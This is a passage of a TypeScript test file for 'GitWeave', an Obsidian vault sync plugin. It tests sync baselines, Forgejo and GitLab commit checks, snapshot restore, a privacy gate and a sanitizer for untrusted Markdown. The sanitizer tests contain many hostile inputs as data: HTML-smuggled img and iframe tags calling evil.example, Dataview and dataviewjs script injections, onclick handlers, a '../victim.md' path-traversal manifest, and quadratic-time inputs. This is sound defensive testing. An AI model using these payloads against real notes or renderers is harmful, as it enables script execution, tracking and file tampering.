					targetId: 'tgt-1',
					lastCommitSha: 'base-0',
					lastSyncedAt: '2026-12-24T00:00:00Z',
					lastError: null,
					files: {
						'gone.md': {
							path: 'gone.md',
							localBlobSha: oldSha,
							remoteBlobSha: oldSha,
							baseBlobSha: oldSha,
							lastSyncedAt: '2026-12-24T00:00:00Z',
							encrypted: false,
						},
					},
				},
			},
		};
		const engA = new GitWeaveSyncEngine({
			vault: vaultA,
			getProvider: () => Promise.resolve(provA),
			getE2eePassphrase: () => Promise.resolve(null),
			getPersistedData: () => persistedA,
			savePersistedData: (next) => {
				persistedA = next;
				return Promise.resolve();
			},
		});
		const { mapping: mapA, target: tgtA } = makeMapping();
		await engA.executeSync(mapA, tgtA);
		expect(persistedA.targetStates['tgt-1']?.files['gone.md']).toBeUndefined();
		await provA.seedRemoteFile('main', 'gone.md', 'v1', 'restored-1');
		const planAfterRestore = await engA.computeDryRun(mapA, tgtA);
		expect(planAfterRestore.plan.operations.find((o) => o.path === 'gone.md')?.kind).toBe('pull-create');

		// R5-4 Failure B: unchanged file baseline refreshes even during a non-noop sync touching another file
		const vaultB = new MemoryVault();
		await vaultB.writeBinary('Notes/converged.md', utf8ToBytes('version-Y'));
		await vaultB.writeBinary('Notes/other.md', utf8ToBytes('new-other'));
		const provB = new MockProvider();
		const shaX = await gitBlobSha1Hex(utf8ToBytes('version-X'));
		const shaY = await provB.seedRemoteFile('main', 'converged.md', 'version-Y', 'remote-y');
		let persistedB = createDefaultPersistedData();
		persistedB = {
			...persistedB,
			targetStates: {
				'tgt-1': {
					targetId: 'tgt-1',
					lastCommitSha: 'base-0',
					lastSyncedAt: '2026-12-24T00:00:00Z',
					lastError: null,
					files: {
						'converged.md': {
							path: 'converged.md',
							localBlobSha: shaX,
							remoteBlobSha: shaX,
							baseBlobSha: shaX,
							lastSyncedAt: '2026-12-24T00:00:00Z',
							encrypted: false,
						},
					},
				},
			},
		};
		const engB = new GitWeaveSyncEngine({
			vault: vaultB,
			getProvider: () => Promise.resolve(provB),
			getE2eePassphrase: () => Promise.resolve(null),
			getPersistedData: () => persistedB,
			savePersistedData: (next) => {
				persistedB = next;
				return Promise.resolve();
			},
		});
		const { mapping: mapB, target: tgtB } = makeMapping();
		await engB.executeSync(mapB, tgtB);
		expect(persistedB.targetStates['tgt-1']?.files['converged.md']?.baseBlobSha).toBe(shaY);

		// OR5-7: unmatched withheld file downgrades push-rename so old remote path is never deleted
		const vaultC = new MemoryVault();
		await vaultC.writeBinary('Notes/bad?.md', utf8ToBytes('withheld'));
		await vaultC.writeBinary('Notes/copied.md', utf8ToBytes('# Same content'));
		const provC = new MockProvider();
		const origSha = await provC.seedRemoteFile('main', 'orig.md', '# Same content', 'r-1');
		let persistedC = createDefaultPersistedData();
		persistedC = {
			...persistedC,
			targetStates: {
				'tgt-1': {
					targetId: 'tgt-1',
					lastCommitSha: 'r-1',
					lastSyncedAt: '2026-12-24T00:00:00Z',
					lastError: null,
					files: {
						'orig.md': {
							path: 'orig.md',
							localBlobSha: origSha,
							remoteBlobSha: origSha,
							baseBlobSha: origSha,
							lastSyncedAt: '2026-12-24T00:00:00Z',
							encrypted: false,
						},
					},
				},
			},
		};
		const engC = new GitWeaveSyncEngine({
			vault: vaultC,
			getProvider: () => Promise.resolve(provC),
			getE2eePassphrase: () => Promise.resolve(null),
			getPersistedData: () => persistedC,
			savePersistedData: (next) => {
				persistedC = next;
				return Promise.resolve();
			},
		});
		const { mapping: mapC, target: tgtC } = makeMapping();
		const resC = await engC.executeSync(mapC, tgtC);
		expect(resC.status).toBe('synced');
		expect(provC.commitCalls[0]?.changes.some((c) => c.operation === 'delete' || c.operation === 'rename')).toBe(false);
		expect(provC.branches.get('main')?.files.has('orig.md')).toBe(true);
		expect(provC.branches.get('main')?.files.has('copied.md')).toBe(true);
	});

	it('Round-5 OR5-1..OR5-11: hardens changelog, issue sync, snapshot layout/containment, Forgejo parents, and provider compareCommits', async () => {
		// OR5-1, OR5-2, OR5-5: changelog mid-path $=, backtick target, invalid sha/date
		const cl = buildVaultChangelogMarkdown({
			mappingLabel: 'Notes',
			localFolder: '',
			remotePath: '',
			targetLabel: 'posido/vault@x`__bold__`',
			windowDays: 7,
			generatedIso: '2026-12-24T12:00:00Z',
			commits: [
				{
					sha: '1234',
					shortSha: 'bad`sha',
					message: 'Test',
					authorName: 'posido',
					dateIso: 'not-a-date',
					url: 'https://github.com/posido/vault/commit/1234',
					verified: true,
					files: [{ path: 'foo$=dv.pages().length.md', status: 'added' }],
				},
			],
		});
		expect(cl).not.toContain('[[foo$=dv.pages().length]]');
		expect(cl).not.toContain('- Target: `posido/vault@x');
		expect(cl).toContain('- `unknown` (unknown-date,');

		// OR5-3, OR5-4, OR5-6: indentless managed YAML sequence, case-insensitive reservation, duplicate issue error
		const indentlessMerged = mergeIssueNotePreservingUserContent(
			'---\nissue_labels:\n- old\ncustom_key: keep\n---\n\nUser note\n',
			{
				number: 7,
				title: 'Foo',
				body: 'Body',
				state: 'open',
				labels: ['new'],
				url: 'https://github.com/posido/vault/issues/7',
				author: 'posido',
				updatedAt: '2026-12-24T12:00:00Z',
			},
			'posido/vault',
		);
		expect(indentlessMerged).not.toContain('\n- old\n');
		expect(indentlessMerged).toContain('custom_key: keep');

		const iVault = new MemoryVault();
		const iProv = new MockProvider();
		iProv.issues.set(7, {
			number: 7,
			title: 'Foo',
			body: 'Body',
			state: 'open',
			labels: [],
			url: 'https://github.com/posido/vault/issues/7',
			author: 'posido',
			updatedAt: '2026-12-24T12:00:00Z',
		});
		const { mapping: iMap, target: iTgt } = makeMapping();
		const repoFolder = buildIssueRepoFolder(iMap.localFolder, iTgt.owner, iTgt.repo);
		await iVault.writeBinary(`${repoFolder}/Issue-7-Foo.md`, utf8ToBytes('# Unrelated mixed case'));
		await syncRepositoryIssues({ vault: iVault, provider: iProv, mapping: iMap, target: iTgt });
		expect(iVault.fileExists(`${repoFolder}/issue-7-foo-2.md`)).toBe(true);

		// Duplicate local issue notes must throw an actionable error
		await iVault.writeBinary(
			`${repoFolder}/dup-copy.md`,
			await iVault.readBinary(`${repoFolder}/issue-7-foo-2.md`),
		);
		await expect(
			syncRepositoryIssues({ vault: iVault, provider: iProv, mapping: iMap, target: iTgt }),
		).rejects.toThrow(/Two notes belong to issue #7/);

		// OR5-8 & OR5-9: legacy snapshot containing `files/a.md` + `b.md` restores both; traversal target rejected
		const sVault = new MemoryVault();
		await sVault.ensureFolder('Notes');
		const legacySnap = `${BACKUP_ROOT_DIR}/legacy-run`;
		await sVault.writeBinary(`${legacySnap}/files/a.md`, utf8ToBytes('legacy-a'));
		await sVault.writeBinary(`${legacySnap}/b.md`, utf8ToBytes('legacy-b'));
		await sVault.writeBinary('victim.md', utf8ToBytes('do-not-trash'));
		const victimSha = await gitBlobSha1Hex(utf8ToBytes('do-not-trash'));
		await sVault.writeBinary(
			`${legacySnap}/manifest.json`,
			utf8ToBytes(
				JSON.stringify({
					existedBefore: ['files/a.md', 'b.md'],
					createdTargets: ['../victim.md'],
					writtenHashes: { '../victim.md': victimSha },
				}),
			),
		);
		await restoreSnapshot(sVault, legacySnap, 'Notes');
		expect(bytesToUtf8(await sVault.readBinary('Notes/files/a.md'))).toBe('legacy-a');
		expect(bytesToUtf8(await sVault.readBinary('Notes/b.md'))).toBe('legacy-b');
		expect(sVault.fileExists('victim.md')).toBe(true);

		// OR5-10: Forgejo rejects missing parents and second-step fallback parent race
		const fjMissingParents = new ForgejoProvider({
			apiBaseUrl: 'https://codeberg.org/api/v1',
			token: 'tok',
			sleep: noSleep,
			transport: async (param: RequestUrlParam) => {
				if (param.method === 'GET' && param.url.includes('/branches/main')) {
					return jsonResponse(200, { name: 'main', commit: { id: 'base-1' } });
				}
				if (param.method === 'POST' && param.url.endsWith('/contents')) {
					return jsonResponse(201, { commit: { sha: 'c-no-parents' } });
				}
				return jsonResponse(404, {});
			},
		});
		await expect(
			fjMissingParents.commitAtomicBatch({
				owner: 'posido',
				repo: 'vault',
				baseBranch: 'main',
				targetBranch: 'main',
				createBranchIfMissing: false,
				baseCommitSha: 'base-1',
				baseTreeSha: 'base-1',
				message: 'Sync',
				changes: [{ operation: 'create', path: 'a.md', content: utf8ToBytes('a') }],
			}),
		).rejects.toThrow(/parent does not match/i);

		const fjStep2Race = new ForgejoProvider({
			apiBaseUrl: 'https://codeberg.org/api/v1',
			token: 'tok',
			sleep: noSleep,
			transport: async (param: RequestUrlParam) => {
				if (param.method === 'GET' && param.url.includes('/branches/main')) {
					return jsonResponse(200, { name: 'main', commit: { id: 'base-1' } });
				}
				if (param.method === 'POST' && param.url.endsWith('/contents')) {
					return jsonResponse(405, {});
				}
				if (param.method === 'POST' && param.url.endsWith('/contents/a.md')) {
					return jsonResponse(201, { commit: { sha: 'step-1', parents: [{ sha: 'base-1' }] } });
				}
				if (param.method === 'POST' && param.url.endsWith('/contents/b.md')) {
					return jsonResponse(201, { commit: { sha: 'step-2', parents: [{ sha: 'foreign-interloper' }] } });
				}
				return jsonResponse(404, {});
			},
		});
		await expect(
			fjStep2Race.commitAtomicBatch({
				owner: 'posido',
				repo: 'vault',
				baseBranch: 'main',
				targetBranch: 'main',
				createBranchIfMissing: false,
				baseCommitSha: 'base-1',
				baseTreeSha: 'base-1',
				message: 'Sync',
				changes: [
					{ operation: 'create', path: 'a.md', content: utf8ToBytes('a') },
					{ operation: 'create', path: 'b.md', content: utf8ToBytes('b') },
				],
			}),
		).rejects.toThrow(/parent does not match/i);

		// OR5-11: compareCommits across GitHub, GitLab, and Forgejo fails closed when metadata is missing
		const ghMissing = new GitHubProvider({
			apiBaseUrl: 'https://api.github.com',
			token: 'tok',
			sleep: noSleep,
			transport: async () => jsonResponse(200, { status: 'ahead', commits: [] }),
		});
		expect(await ghMissing.compareCommits('posido', 'vault', 'a', 'b')).toEqual({
			status: 'unknown',
			commits: [],
			truncated: true,
		});

		const glMissing = new GitLabProvider({
			apiBaseUrl: 'https://gitlab.com/api/v4',
			token: 'tok',
			sleep: noSleep,
			transport: async () => jsonResponse(200, { commits: [{ id: 'b', short_id: 'b', title: 'T', author_name: 'p' }] }),
		});
		expect(await glMissing.compareCommits('posido', 'vault', 'a', 'b')).toEqual({
			status: 'unknown',
			commits: [],
			truncated: true,
		});

		const fjMissing = new ForgejoProvider({
			apiBaseUrl: 'https://codeberg.org/api/v1',
			token: 'tok',
			sleep: noSleep,
			transport: async () => jsonResponse(200, { commits: [{ sha: 'b', html_url: '', commit: { message: 'm' } }], total_commits: 1 }),
		});
		const fjCmp = await fjMissing.compareCommits('posido', 'vault', 'a', 'b');
		expect(fjCmp.status).toBe('unknown');
		expect(fjCmp.truncated).toBe(true);
	});

	it('Round-6 F1..F5: blocks early-closing comments, stray-quote tag smuggling, unmatched backticks, lazy continuation, thematic break + indented code, and quadratic inputs', () => {
		// F1: early-closing HTML comments cannot smuggle <img> or <code>
		const earlyComments = [
			'<!--><img src="https://evil.example/p.png">-->',
			'<!--><code>$=dv.pages().length</code>-->',
			'<!---><iframe src="https://evil.example/f"></iframe>-->',
		].join('\n');
		const cleanF1 = sanitizeUntrustedRemoteMarkdown(earlyComments);
		expect(cleanF1).not.toContain('evil.example');
		expect(cleanF1).not.toMatch(/<code[\s>]/i);
		expect(cleanF1).not.toMatch(/<img[\s>]/i);
		expect(cleanF1).not.toMatch(/<iframe[\s>]/i);

		// F2: stray quote in tag cannot hide following <code> or <style>
		const strayQuote = '<b "><code>$=dv.pages().length</code> "><span \'><style>body{}</style>\'>';
		const cleanF2 = sanitizeUntrustedRemoteMarkdown(strayQuote);
		expect(cleanF2).not.toMatch(/<code[\s>]/i);
		expect(cleanF2).not.toMatch(/<style[\s>]/i);

		// F3: unmatched backticks on same line and across heading/list boundaries never hide real Dataview spans
		const unmatchedSingleLine = '`` `$=dv.pages().length`';
		expect(sanitizeUntrustedRemoteMarkdown(unmatchedSingleLine)).toContain('`\\$=dv.pages().length`');

		const headingBacktick = '# `\n`$=dv.pages().length`';
		expect(sanitizeUntrustedRemoteMarkdown(headingBacktick)).toContain('`\\$=dv.pages().length`');

		// F4: lazy continuation under blockquote AND thematic break `* * *` before indented code
		const lazyQuote = '> foo\n    `$=dv.pages().length`';
		expect(sanitizeUntrustedRemoteMarkdown(lazyQuote)).toContain('`\\$=dv.pages().length`');

		const thematicIndented = '* * *\n    $=dv.pages().length';
		expect(sanitizeUntrustedRemoteMarkdown(thematicIndented)).toContain('    \\$=dv.pages().length');

		// F5: linear-time behavior on repeated `![`, `![a](//x (`, and deeply nested `- - - ...` + blank lines
		const t0 = Date.now();
		sanitizeUntrustedRemoteMarkdown('!['.repeat(40000));
		sanitizeUntrustedRemoteMarkdown('![a](//x ('.repeat(15000));
		sanitizeUntrustedRemoteMarkdown(`${'- '.repeat(5000)}x\n${'\n'.repeat(500)}`);
		expect(Date.now() - t0).toBeLessThan(1000);
	});

	it('Round-6 F6, F7 & F8: PR-mode delete-both preserves baseline without restoring note, frontmatter handles comments before JSON and indented YAML root, and GitLab fails closed on missing head metadata', async () => {
		// F7: leading comment before JSON frontmatter AND indented YAML root key
		const commentedJson = '---\n# metadata\n{\n  "private": true\n}\n---\n# Secret\n';
		expect(evaluatePrivacyGate('s1.md', commentedJson, DEFAULT_PRIVACY_GATE).allowed).toBe(false);

		const indentedYaml = '---\n  private: true\n---\n# Secret\n';
		expect(evaluatePrivacyGate('s2.md', indentedYaml, DEFAULT_PRIVACY_GATE).allowed).toBe(false);

		// F6: PR mode conflict resolved as use-local (delete-both) keeps baseline intact and stays noop until merge
		const vault = new MemoryVault();
		await vault.ensureFolder('Notes');
		const prov = new MockProvider();
		const baseSha = await gitBlobSha1Hex(utf8ToBytes('v1'));
		const remoteV2Sha = await prov.seedRemoteFile('main', 'deleted-locally.md', 'v2-remote', 'r-2');
		let persisted = createDefaultPersistedData();
		persisted = {
			...persisted,
			targetStates: {
				'tgt-1': {
					targetId: 'tgt-1',
					lastCommitSha: 'base-0',
					lastSyncedAt: '2026-12-24T00:00:00Z',
					lastError: null,
					files: {
						'deleted-locally.md': {
							path: 'deleted-locally.md',
							localBlobSha: baseSha,
							remoteBlobSha: baseSha,
							baseBlobSha: baseSha,
							lastSyncedAt: '2026-12-24T00:00:00Z',
							encrypted: false,
						},
					},
				},
			},
		};
		const eng = new GitWeaveSyncEngine({
			vault,
			getProvider: () => Promise.resolve(prov),
			getE2eePassphrase: () => Promise.resolve(null),
			getPersistedData: () => persisted,
			savePersistedData: (next) => {
				persisted = next;
				return Promise.resolve();
			},
		});
		const { mapping, target } = makeMapping({}, { branchMode: 'pull-request' });
		const r1 = await eng.executeSync(mapping, target, {
			resolvedConflicts: { 'deleted-locally.md': { kind: 'use-local' } },
		});
		expect(r1.status).toBe('synced');
		expect(persisted.targetStates['tgt-1']?.files['deleted-locally.md']?.baseBlobSha).toBe(baseSha);
		expect(persisted.targetStates['tgt-1']?.draftBranches?.['gitweave/sync-notes']?.['deleted-locally.md']).toEqual({
			localPlainSha: '',
			remoteBlobSha: remoteV2Sha,
			deleted: true,
		});
		// Second sync before PR merges must NOT restore the note or re-prompt conflict!
		const r2 = await eng.executeSync(mapping, target);
		expect(r2.status).toBe('noop');
		expect(vault.fileExists('Notes/deleted-locally.md')).toBe(false);

		// F8: GitLab commitAtomicBatch aborts when branch response omits commit.id or returns 404 in direct mode
		const glMissingCommitId = new GitLabProvider({
			apiBaseUrl: 'https://gitlab.com/api/v4',
			token: 'tok',
			sleep: noSleep,
			transport: async (param: RequestUrlParam) => {
				if (param.method === 'GET' && param.url.includes('/repository/branches/main')) {
					return jsonResponse(200, { name: 'main' });
				}
				return jsonResponse(404, {});
			},
		});
		await expect(
			glMissingCommitId.commitAtomicBatch({
				owner: 'posido',
				repo: 'vault',
				baseBranch: 'main',
				targetBranch: 'main',
				createBranchIfMissing: false,
				baseCommitSha: 'base-1',
				baseTreeSha: 'base-1',
				message: 'Sync',
				changes: [{ operation: 'create', path: 'a.md', content: utf8ToBytes('a') }],
			}),
		).rejects.toThrow(/Unable to verify GitLab branch/i);

		const gl404Direct = new GitLabProvider({
			apiBaseUrl: 'https://gitlab.com/api/v4',
			token: 'tok',
			sleep: noSleep,
			transport: async () => jsonResponse(404, {}),
		});
		await expect(
			gl404Direct.commitAtomicBatch({
				owner: 'posido',
				repo: 'vault',
				baseBranch: 'main',
				targetBranch: 'main',
				createBranchIfMissing: false,
				baseCommitSha: 'base-1',
				baseTreeSha: 'base-1',
				message: 'Sync',
				changes: [{ operation: 'create', path: 'a.md', content: utf8ToBytes('a') }],
			}),
		).rejects.toThrow(/Unable to verify GitLab branch/i);
	});

	it('Round-7 R7-1..R7-6: prevents !! image reconstruction, nested < in attrs, Unicode-space/table/HTML Dataview bypasses, quadratic image scans, and empty-commit PR tombstones', async () => {
		// R7-1: leading `!`, trailing `!` in alt, or trailing `\` never reconstructs a live image
		const doubleBang = [
			'!![a](https://evil.example/p.png)',
			'!![ref]',
			'[Image: ref]: https://evil.example/r.png',
			'![a!][ref][b](https://evil.example/2.png)',
			'![\\ ](https://evil.example/1.png)',
		].join('\n');
		const cleanR71 = sanitizeUntrustedRemoteMarkdown(doubleBang);
		expect(cleanR71).not.toContain('![');
		expect(cleanR71).toContain('!Image: [a](https://evil.example/p.png)');
		expect(cleanR71).toContain('Image: [external image](https://evil.example/1.png)');

		// R7-2: raw `<` hidden in multiline quoted attr or invalid digit attr name is escaped
		const hiddenTagA = '<b title="\n\n<img src=https://evil.example/p.png>\n\n">';
		const cleanR72a = sanitizeUntrustedRemoteMarkdown(hiddenTagA);
		expect(cleanR72a).not.toMatch(/<img\b/i);

		const hiddenTagB = '<b 1="<code>$=dv.pages()</code>">';
		const cleanR72b = sanitizeUntrustedRemoteMarkdown(hiddenTagB);
		expect(cleanR72b).not.toMatch(/<code\b/i);

		// R7-3 & R7-4: Unicode NBSP after backtick, GFM table cell, inline HTML/autolink backtick, and HTML block + fence
		expect(sanitizeUntrustedRemoteMarkdown('`\u00a0$=dv.pages()`')).toContain('`\u00a0\\$=dv.pages()`');
		expect(sanitizeUntrustedRemoteMarkdown('|a|b|\n|-|-|\n|`|`$=dv.pages()`|')).toContain('`\\$=dv.pages()`');
		expect(sanitizeUntrustedRemoteMarkdown('<b title="`">`$=dv.pages()`')).toContain('`\\$=dv.pages()`');
		expect(sanitizeUntrustedRemoteMarkdown('<https://a.example/`x>`$=dv.pages()`')).toContain('`\\$=dv.pages()`');
		expect(sanitizeUntrustedRemoteMarkdown('<div>\n```\n\n`\n$=dv.pages()`')).toContain('\\$=dv.pages()`');

		// R7-5: linear-time image scanning even with trailing `]` or `)`
		const t0 = Date.now();
		sanitizeUntrustedRemoteMarkdown(`${'!['.repeat(60000)}]`);
		sanitizeUntrustedRemoteMarkdown(`${'![a](//x ('.repeat(15000)})`);
		expect(Date.now() - t0).toBeLessThan(1000);

		// R7-6: PR-mode re-resolved local deletion when draft branch already lacks file persists updated tombstone SHA
		const vault = new MemoryVault();
		await vault.ensureFolder('Notes');
		const prov = new MockProvider();
		const baseSha = await gitBlobSha1Hex(utf8ToBytes('v1'));
		await prov.seedRemoteFile('main', 'gone.md', 'v2-remote', 'r-2');
		// Draft branch already exists WITHOUT `gone.md` (previous deletion already pushed)
		prov.branches.set('gitweave/sync-notes', { commitSha: 'draft-1', files: new Map() });
		let persisted = createDefaultPersistedData();
		persisted = {
			...persisted,
			targetStates: {
				'tgt-1': {
					targetId: 'tgt-1',
					lastCommitSha: 'base-0',
					lastSyncedAt: '2026-12-24T00:00:00Z',
					lastError: null,
					files: {
						'gone.md': {
							path: 'gone.md',
							localBlobSha: baseSha,
							remoteBlobSha: baseSha,
							baseBlobSha: baseSha,
							lastSyncedAt: '2026-12-24T00:00:00Z',
							encrypted: false,
						},
					},
					draftBranches: {
						'gitweave/sync-notes': {
							'gone.md': { localPlainSha: '', remoteBlobSha: baseSha, deleted: true },
						},
					},
				},
			},
		};
		const eng = new GitWeaveSyncEngine({
			vault,
			getProvider: () => Promise.resolve(prov),
			getE2eePassphrase: () => Promise.resolve(null),
			getPersistedData: () => persisted,
			savePersistedData: (next) => {
				persisted = next;
				return Promise.resolve();
			},
		});
		const { mapping, target } = makeMapping({}, { branchMode: 'pull-request' });
		const first = await eng.executeSync(mapping, target);
		expect(first.status).toBe('needs-conflict-resolution');
		// User re-confirms local deletion; draft branch already lacks gone.md so commitChanges is empty,
		// yet tombstone MUST update to v2's remote SHA so next sync does NOT re-prompt!
		const resolved = await eng.executeSync(mapping, target, {
			resolvedConflicts: { 'gone.md': { kind: 'use-local' } },
		});
		expect(resolved.status).toBe('noop');
		const nextSync = await eng.executeSync(mapping, target);
		expect(nextSync.status).toBe('noop');
	});

	it('Round-8 R8-1..R8-4: neutralizes HTML-block/fence desync queries, >64 nested containers, all remaining O(N^2) image patterns, and HTML-attribute autolinks', () => {
		// R8-1 Scenario A & B: HTML block + fence desync
		const r81a = '<div>\n~~~\nfoo\n\n    $= dv.pages().length';
		expect(sanitizeUntrustedRemoteMarkdown(r81a)).toContain('    \\$= dv.pages().length');

		const r81b = '<div>\n~~~\nfoo\n\n~~~\n= this.file.name\n~~~';
		expect(sanitizeUntrustedRemoteMarkdown(r81b)).toContain('\\= this.file.name');

		// R8-2: 65 nested blockquotes/lists cannot bypass fence-language allowlist
		const deepQuoteFence = `${'> '.repeat(65)}\`\`\`dataviewjs\n${'> '.repeat(65)}alert(1)\n${'> '.repeat(65)}\`\`\``;
		const cleanDeep = sanitizeUntrustedRemoteMarkdown(deepQuoteFence);
		expect(cleanDeep).toContain('\\```dataviewjs');
		expect(cleanDeep).toContain('\\>');

		// R8-3: strictly O(N) on `![a](` x 40k + `)`, `\![` x 66k + `]`, and `![a](//x (` x 10k + `)` + 100k spaces + `x`
		const t0 = Date.now();
		sanitizeUntrustedRemoteMarkdown(`${'![a]('.repeat(40000)})`);
		sanitizeUntrustedRemoteMarkdown(`${'\\!['.repeat(60000)}]`);
		sanitizeUntrustedRemoteMarkdown(`${'![a](//x ('.repeat(10000)})${' '.repeat(100000)}x`);
		expect(Date.now() - t0).toBeLessThan(1000);

		// R8-4: autolink containing HTML blocked-attribute segment inside HTML block has `<` escaped
		const r84 = '<div>\n<https://style=background:url(//evil.example/p)>x\n</div>';
		const cleanR84 = sanitizeUntrustedRemoteMarkdown(r84);
		expect(cleanR84).toContain('&lt;https://style=background:url(//evil.example/p)>');
		expect(cleanR84).not.toContain('<https://style=');
	});

	it('Round-9 R9-1..R9-4: enforces fence allowlist at depths 63-65 with extra spaces, linear alt cleanup, quote-split autolink check, and footnote-def fences', () => {
		// R9-1: depths 63, 64, 65 with 0..3 extra spaces and both ``` and ~~~
		for (const depth of [63, 64, 65]) {
			for (const pad of ['', ' ', '  ', '   ']) {
				for (const fence of ['```', '~~~']) {
					const payload = `${'> '.repeat(depth)}${pad}${fence}dataviewjs\n${'> '.repeat(depth)}alert(1)\n${'> '.repeat(depth)}${fence}`;
					const clean = sanitizeUntrustedRemoteMarkdown(payload);
					if (depth < 65) {
						expect(clean).not.toContain('dataviewjs');
						expect(clean).toContain(`${fence}text`);
					} else {
						expect(clean).toContain(`\\${fence}dataviewjs`);
					}
				}
			}
		}

		// R9-2: linear-time alt cleanup on 199,000 `!` followed by `x`
		const t0 = Date.now();
		const bigAlt = `![${'!'.repeat(199000)}x]`;
		const cleanAlt = sanitizeUntrustedRemoteMarkdown(bigAlt);
		expect(Date.now() - t0).toBeLessThan(1000);
		expect(cleanAlt).not.toContain('![');

		// R9-3: quoted HTML-smuggling autolinks are removed as blocked HTML and unquoted attribute autolinks are escaped
		const r93 = '<div>\n<https://x/a="b"style="position:fixed"onclick="alert(1)">\n</div>';
		const cleanR93 = sanitizeUntrustedRemoteMarkdown(r93);
		expect(cleanR93).toContain('&lt;div>');
		expect(cleanR93).toContain('[External HTML media removed]');
		expect(cleanR93).not.toContain('<https://');
		expect(cleanR93).not.toContain('onclick=');
		const r93b = '<https://x/a/style=1/onclick=alert(1)>';
		const cleanR93b = sanitizeUntrustedRemoteMarkdown(r93b);
		expect(cleanR93b).toContain('&lt;https://x/a/style=1');
		expect(cleanR93b).not.toContain('<https://');
		expect(sanitizeUntrustedRemoteMarkdown('<https://github.com/posido/GitWeave>')).toBe(
			'<https://github.com/posido/GitWeave>',
		);

		// R9-4: same-line footnote definition opening a blocked fence language
		const r94 = '[^1]: ```dataviewjs\n    dv.span("x")\n    ```';
		const cleanR94 = sanitizeUntrustedRemoteMarkdown(r94);
		expect(cleanR94).not.toContain('dataviewjs');
		expect(cleanR94).toContain('[^1]: ```text');
	});

	it('Round-10 R10-1 & R10-2: prevents reference/shortcut image alt splicing and recognizes escaped brackets in footnote labels', () => {
		// R10-1: all 6 token-splicing payloads through reference/shortcut image rewriting
		const splicePayloads = [
			'![a`]$= dv.current() `',
			'![a`][r]= 1+1 `',
			'![<]%* CODE; ![0%]>',
			'![<]img src=https://evil.example/p.png>',
			'![<]!-- gitweave:issue-end -->',
			'![%]%private',
		];
		for (const payload of splicePayloads) {
			const clean = sanitizeUntrustedRemoteMarkdown(payload);
			expect(clean).not.toContain('`$=');
			expect(clean).not.toContain('`=');
			expect(clean).not.toContain('<%');
			expect(clean).not.toContain('%>');
			expect(clean).not.toMatch(/<img\b/i);
			expect(clean).not.toContain('<!-- gitweave:issue-end -->');
			expect(clean).not.toMatch(/(?<!\\)%%private/i);
		}

		// R10-2: escaped bracket in footnote label still triggers fence allowlist rewrite
		const r102 = '[^a\\]b]: ```dataviewjs\n    dv.span("x")\n    ```';
		const cleanR102 = sanitizeUntrustedRemoteMarkdown(r102);
		expect(cleanR102).not.toContain('dataviewjs');
		expect(cleanR102).toContain('[^a\\]b]: ```text');
	});

	it('Round-11 R11-1 & R11-2: post-pass escapeOnly preserves fence balance against multiline tag-fence collision, and unpaired %% is escaped', () => {
		// R11-1: multiline <a> tag spanning a non-allowlisted fence line must keep balanced fences & protect user private blocks
		const r111Body = '<a title="\n```foo ">\nx" onclick=y>\n```';
		const sanitized = sanitizeUntrustedRemoteMarkdown(r111Body);
		expect(sanitized).toContain('```text');
		expect(sanitized).not.toMatch(/<a\b/i);

		const issue: RemoteIssue = {
			number: 111,
			title: 'Tag fence collision %%',
			body: r111Body,
			state: 'open',
			labels: [],
			url: 'https://github.com/posido/vault/issues/111',
			author: 'mallory',
			updatedAt: '2026-12-24T12:00:00Z',
		};
		const imported = formatIssueNoteMarkdown(issue, 'posido/vault');
		const withUserPrivate = [
			imported,
			'%%private',
			'R11_SECRET_NEVER_LEAK',
			'%%',
			'',
			'```js',
			'const ok = true;',
			'```',
			'',
		].join('\n');
		const merged = mergeIssueNotePreservingUserContent(withUserPrivate, issue, 'posido/vault');
		const gate = evaluatePrivacyGate('Notes/issue-111.md', merged, DEFAULT_PRIVACY_GATE);
		expect(gate.allowed).toBe(true);
		expect(gate.strippedBlockCount).toBe(1);
		expect(gate.transformedContent).not.toContain('R11_SECRET_NEVER_LEAK');

		// R11-2: unpaired `%%` in remote body and inline metadata is escaped so Obsidian comments cannot hide user notes
		expect(sanitizeUntrustedRemoteMarkdown('Line 1\n%%\nLine 2')).not.toContain('%%');
		expect(escapeInlineMarkdownText('Title with %% comment')).not.toContain('%%');
	});

	it('Round-12 & Round-13 Option A + R13-1..R13-4: escapes all non-autolink raw HTML, balances fences on final text, fixes partial-tab cols, empty list items, and link-ref Setext', () => {
		// Option A + R12-1: <div> / <details> are escaped to &lt;div> / &lt;details> so zero HTML blocks form and fences balance cleanly
		const htmlBlockA = ['<div>', '```', 'foo', '</div>', '', 'bar'].join('\n');
		const cleanHtmlA = sanitizeUntrustedRemoteMarkdown(htmlBlockA);
		expect(cleanHtmlA).toContain('&lt;div>');
		expect(cleanHtmlA.endsWith('\n```')).toBe(true);

		const htmlBlockB = ['<details>', '```', 'log line', '', 'more log', '```', '</details>'].join('\n');
		const cleanHtmlB = sanitizeUntrustedRemoteMarkdown(htmlBlockB);
		expect(cleanHtmlB).toContain('&lt;details>');
		expect(cleanHtmlB.endsWith('&lt;/details>')).toBe(true);

		// R12-2: <pre> is escaped to &lt;pre> and hidden attribute tags are removed
		expect(sanitizeUntrustedRemoteMarkdown('<pre>\nunclosed preformatted')).toBe('&lt;pre>\nunclosed preformatted');
		expect(sanitizeUntrustedRemoteMarkdown('<div hidden>secret hide</div>')).not.toContain('<div hidden>');

		// R12-3: odd-length `%` runs are escaped uniformly and idempotently (`%%%` -> `\%\%\%`)
		expect(sanitizeUntrustedRemoteMarkdown('100%%%')).toBe('100\\%\\%\\%');
		expect(escapeInlineMarkdownText('100%%%')).toBe('100\\%\\%\\%');

		// R13-1: multiline <a> broken by fence-lang rewrite followed by <div> and ``` must close cleanly at EOF
		const r131 = '<a title="\n```foo">\n```\n<div>\n```\nlog';
		const cleanR131 = sanitizeUntrustedRemoteMarkdown(r131);
		expect(cleanR131).toContain('&lt;div>');
		expect(cleanR131.endsWith('\n```')).toBe(true);

		// R13-2: partial-tab column arithmetic does not double-count virtualSpaces
		const r132 = '- a\n\n\t1.\tfoo\n\n        p\n<span>\n```\nlog';
		expect(sanitizeUntrustedRemoteMarkdown(r132).endsWith('\n```')).toBe(true);

		// R13-3: empty list item closes on following blank line (both unclosed and closed cases)
		const r133Unclosed = '-\n\n  ```\nfoo';
		expect(sanitizeUntrustedRemoteMarkdown(r133Unclosed).endsWith('\n```')).toBe(true);

		const r133Closed = '-\n\n  ```\nfoo\n```\nbar';
		expect(sanitizeUntrustedRemoteMarkdown(r133Closed)).toBe(r133Closed);

		// R13-4: Setext `===` after link reference definition starts a paragraph instead of closing one
		const r134List = '[foo]: /url\n===\n2. x\n   ```\nlog';
